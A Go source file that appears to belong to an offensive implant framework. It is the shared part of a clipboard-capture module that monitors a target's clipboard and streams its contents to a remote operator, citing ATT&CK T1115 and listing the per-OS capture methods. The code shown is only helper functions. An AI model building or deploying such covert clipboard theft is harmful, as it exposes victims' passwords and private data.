// Package clipboard captures the host clipboard on the target and (optionally)
// monitors it for changes, streaming captured text up to the operator over the
// mesh. It is the native, cross-platform reimplementation of the idea behind
// jakobfriedl/clipboard-monitor-bof (BSD-3-Clause) — but as a first-class peer
// command rather than a COFF BOF, because our synchronous, output-buffered BOF
// loader cannot support the BOF's async monitor mode (no BeaconWakeup /
// BeaconGetStopJobEvent, and Run() only returns output after go() returns).
//
// MITRE ATT&CK: T1115 (Clipboard Data).
//
// Per-OS capture:
//   - windows: pure-Go user32/kernel32 (OpenClipboard/GetClipboardData), no cgo.
//     CF_UNICODETEXT/CF_TEXT for text, CF_DIB → base64 BMP for images.
//     Change detection uses the kernel's GetClipboardSequenceNumber.
//   - darwin: `pbpaste` for text; images best-effort via `pngpaste` when present.
//   - linux: `wl-paste` (Wayland) or `xclip`/`xsel` (X11) for text.
//
// On non-Windows the OS gives us no clipboard sequence counter, so change
// detection falls back to hashing the captured text — an image-only change may
// be missed unless a text change accompanies it (reported honestly in RestGaps).
package clipboard

import "hash/fnv"

// Kind classifies a capture.
const (
	KindText        = "text"
	KindImage       = "image"
	KindEmpty       = "empty"
	KindUnsupported = "unsupported"
)

// Snapshot is a single clipboard read.
type Snapshot struct {
	Kind     string `json:"kind"`            // text | image | empty | unsupported
	Text     string `json:"text,omitempty"`  // UTF-8 text (KindText)
	ImageB64 string `json:"image,omitempty"` // base64 image (KindImage): BMP on Windows, PNG on macOS
	Bytes    int    `json:"bytes"`           // size of the captured content in bytes
	Note     string `json:"note,omitempty"`  // honesty note (e.g. image capture skipped/unavailable)
}

// hashText is the change token fallback for platforms without a clipboard
// sequence counter (everything but Windows).
func hashText(s string) uint64 {
	h := fnv.New64a()
	h.Write([]byte(s))
	return h.Sum64()
}

// preview returns a single-line, length-bounded rendering of a snapshot for the
// live monitor feed (never the raw image blob).
func preview(s Snapshot, max int) string {
	var p string
	switch s.Kind {
	case KindImage:
		p = "[image " + itoa(s.Bytes) + " bytes]"
	case KindEmpty:
		p = "[empty]"
	case KindText:
		p = collapseWS(s.Text)
	default:
		p = "[" + s.Kind + "]"
	}
	if max > 0 && len(p) > max {
		return p[:max] + "…"
	}
	return p
}

func collapseWS(s string) string {
	out := make([]rune, 0, len(s))
	prevSpace := false
	for _, r := range s {
		if r == '\n' || r == '\r' || r == '\t' {
			r = ' '
		}
		if r == ' ' {
			if prevSpace {
				continue
			}
			prevSpace = true
		} else {
			prevSpace = false
		}
		out = append(out, r)
	}
	return string(out)
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		b[i] = '-'
	}
	return string(b[i:])
}

// RestGaps states, honestly, what clipboard capture does and does not do here.
func RestGaps() []string {
	return restGapsOS()
}
